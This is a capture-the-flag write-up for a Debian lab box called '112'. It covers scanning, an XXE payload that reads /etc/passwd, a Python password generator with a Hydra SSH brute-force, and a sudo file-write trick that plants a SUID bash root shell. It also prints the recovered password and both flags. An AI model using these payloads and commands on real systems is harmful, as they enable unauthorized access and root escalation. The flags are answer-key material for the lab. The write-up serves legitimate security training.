# 112 — Writeup

Target: `192.168.56.115` — Linux Debian, "112" box.
Goal: user.txt → root.txt.

---

## 1. Enumeration

```bash
nmap -sV -sC -p- -T4 --min-rate 5000 192.168.56.115
```

Only two ports are open:

| Port | Service | Version |
|------|---------|---------|
| 22 | SSH | OpenSSH 8.4p1 Debian |
| 80 | HTTP | Apache httpd 2.4.62 |

Web app title: **"XML Parser"**.

---

## 2. Web — XML Parser & XXE

The page just presents a single textarea where you submit XML.

![alt text](image.png)

*▲ Screenshot 1 — XML Parser UI with the XXE payload.*

Payload sent:

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE test [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]>
<stockCheck>
    <productId>&xxe;</productId>
    <storeId>1</storeId>
</stockCheck>
```

The response is a `SimpleXMLElement Object` dump where `[productId]` contains the **contents of `/etc/passwd`** — classic XXE with `SYSTEM`.

![alt text](image-1.png)

*▲ Screenshot 2 — XXE output leaking `/etc/passwd`.*

---

## 3. Credential Hint from `/etc/passwd`

Inside the leaked passwd we see tuf's GECOS field:

```
tuf:x:1000:1000:KQNPHFqG**JHcYJossIe:/home/tuf:/bin/bash
```

The `**` is not a redaction — it's literally what's in the file. This strongly hints at the password format:

```
KQNPHFqG??JHcYJossIe
```

i.e. a fixed 8-char prefix + **two unknown characters** + fixed 10-char suffix.

---

## 4. Brute-forcing the missing characters

A small generator was written to build candidate passwords for the two wildcards:

```python
#!/usr/bin/env python3
# generator — wordlist for KQNPHFqG??JHcYJossIe
import itertools, sys

PREFIX = "KQNPHFqG"
SUFFIX = "JHcYJossIe"

CHARSETS = {
    "lower":       "abcdefghijklmnopqrstuvwxyz",
    "lower_digit": "abcdefghijklmnopqrstuvwxyz0123456789",
    "alnum":       "abcdefghijklmnopqrstuvwxyz"
                   "ABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789",
    "printable":   "".join(chr(c) for c in range(33, 127)),
    "full":        "".join(chr(c) for c in range(32, 127)),
}

def gen(chars, include_literal=True):
    seen = set()
    for a, b in itertools.product(chars, repeat=2):
        pw = PREFIX + a + b + SUFFIX
        if pw not in seen:
            seen.add(pw)
            yield pw
    if include_literal:
        lit = PREFIX + "**" + SUFFIX
        if lit not in seen:
            yield lit

if __name__ == "__main__":
    mode = sys.argv[1] if len(sys.argv) > 1 else "lower_digit"
    for pw in gen(CHARSETS[mode]):
        print(pw)
```

Then Hydra over SSH:

```bash
python3 generator.py lower_digit > list112.txt
hydra -l tuf -P list112.txt ssh://192.168.56.115
```

Result:

```
[22][ssh] host: 192.168.56.115  login: tuf  password: KQNPHFqG6mJHcYJossIe
```

So `?? = 6m`.

---

## 5. SSH as tuf — user flag

```bash
ssh tuf@192.168.56.115
```

```bash
tuf@112:~$ cat user.txt
flag{user-b1e12c74f19aac8e57f6fca1ff472905}
```

---

## 6. Privilege Escalation — `sudo /opt/112.sh`

`sudo -l` reveals:

```
(ALL) NOPASSWD: /opt/112.sh
```

The script:

```bash
#!/bin/bash
input_url=""
output_file=""
use_file=false
regex='^https://maze-sec.com/[a-zA-Z0-9/]*$'

while getopts ":u:o:" opt; do
    case ${opt} in
        u) input_url="$OPTARG" ;;
        o) output_file="$OPTARG"; use_file=true ;;
        ...
    esac
done

# checks
[[ -z "$input_url" ]]               && exit 1
[[ ! "$input_url" =~ ^https://maze-sec.com/ ]] && exit 1
[[ ! "$input_url" =~ $regex ]]      && exit 1

if (( RANDOM % 2 )); then
    result="$input_url is a good url."
else
    result="$input_url is not a good url."
fi

if [ "$use_file" = true ]; then
    echo "$result" > "$output_file"
    echo "结果已保存到: $output_file"
else
    echo "$result"
fi
```

Two things to notice:

1. **Arbitrary file write as root** via `-o <path>`. The content is `<URL> is (not) a good url.`
2. **URL is restricted** by `^https://maze-sec.com/[a-zA-Z0-9/]*$`, so the URL can only contain letters, digits, and slashes after the host. No spaces, no dots, no dashes.

The trick: pick a URL that is also a **valid relative path** to an executable we control, overwrite `/opt/112.sh` itself with that URL, then ask sudo to run it again. Because the file has no shebang, bash will interpret the single line as a command → it execs our chosen path with root privileges.

---

## 7. Building the payload (the path trick)

The chosen URL:

```
https://maze-sec.com/null/hack
```

In a POSIX path, `//` collapses to `/`, and the leading `https:` is just a directory name. So the equivalent relative path (relative to `$HOME`) is:

```
https:/maze-sec.com/null/hack
```

Create it and put our script inside:

```bash
mkdir -p ~/'https:/maze-sec.com/null'
cat > ~/'https:/maze-sec.com/null/hack' <<'EOF'
#!/bin/bash
cp /bin/bash shell && chmod 4755 shell
EOF
chmod +x ~/'https:/maze-sec.com/null/hack'
```

---

## 8. Overwriting `/opt/112.sh` and triggering

```bash
sudo /opt/112.sh -u 'https://maze-sec.com/null/hack' -o /opt/112.sh
```

`/opt/112.sh` now contains exactly one line:

```
https://maze-sec.com/null/hack is a good url.
```

Now run it:

```bash
sudo /opt/112.sh
```

What happens step-by-step:

1. sudo `execve`s `/opt/112.sh` — CWD is still `$HOME` (`/home/tuf`).
2. File has no `#!` → kernel returns `ENOEXEC` → sudo re-executes it through `/bin/sh`.
3. `sh` parses the line: first token is the command, the rest are argv.
4. First token is `https://maze-sec.com/null/hack`. Since it contains `/`, `sh` treats it as a **relative path** from CWD.
5. Path after `//` collapsing = `./https:/maze-sec.com/null/hack` — our script.
6. It's executable with `#!/bin/bash` → runs **as root** (sudo's child).
7. Inside: `cp /bin/bash shell && chmod 4755 shell`.

---

## 9. Root

```bash
./shell -p
```

```bash
shell-5.0# id
uid=1000(tuf) gid=1000(tuf) euid=0(root) groups=1000(tuf)

shell-5.0# cat /root/root.txt
flag{root-538dc127225a0c97b060b1ff9570390a}
```

Root flag:

```
flag{root-538dc127225a0c97b060b1ff9570390a}
```

---

## 10. Bonus: why the `/etc/ld.so.preload` route fails

An alternative idea is to use the arbitrary file write to poison `/etc/ld.so.preload` and get our `.so` loaded by the next `sudo` (setuid root). It almost works but hits a subtlety:

`ld.so.preload` splits entries on **spaces, tabs, and colons**. The written line

```
https://maze-sec.com/x is a good url.
```

becomes 7 tokens:

```
https
//maze-sec.com/x
is
not
a
good
url.
```

- `https` has no slash → `ld.so` searches only in its compiled search paths (`/lib`, `/usr/lib`, …), **never in CWD**. So `~/https` is ignored.
- `//maze-sec.com/x` → absolute path `/maze-sec.com/x`, and we cannot create `/maze-sec.com` as tuf.

Hence `cannot open shared object file` for every token. That's why overwriting `/opt/112.sh` itself (path resolved by bash relative to CWD) is the working route.

---

## Summary

| Step | Action | Result |
|------|--------|--------|
| 1 | `nmap` | 22 SSH, 80 Apache — XML Parser |
| 2 | XXE on XML Parser | read `/etc/passwd` |
| 3 | GECOS field | `KQNPHFqG**JHcYJossIe` → 2-char mask |
| 4 | Generator + Hydra | `tuf : KQNPHFqG6mJHcYJossIe` |
| 5 | SSH | `user.txt` |
| 6 | `sudo /opt/112.sh` | arbitrary write as root + strict URL regex |
| 7 | Overwrite `/opt/112.sh` with URL pointing to `/null/hack` via `//` collapse | bash runs our script as root |
| 8 | Copy SUID bash, `./shell -p` | `root.txt` |

**Flags:**
- user: `flag{user-b1e12c74f19aac8e57f6fca1ff472905}`
- root: `flag{root-538dc127225a0c97b060b1ff9570390a}`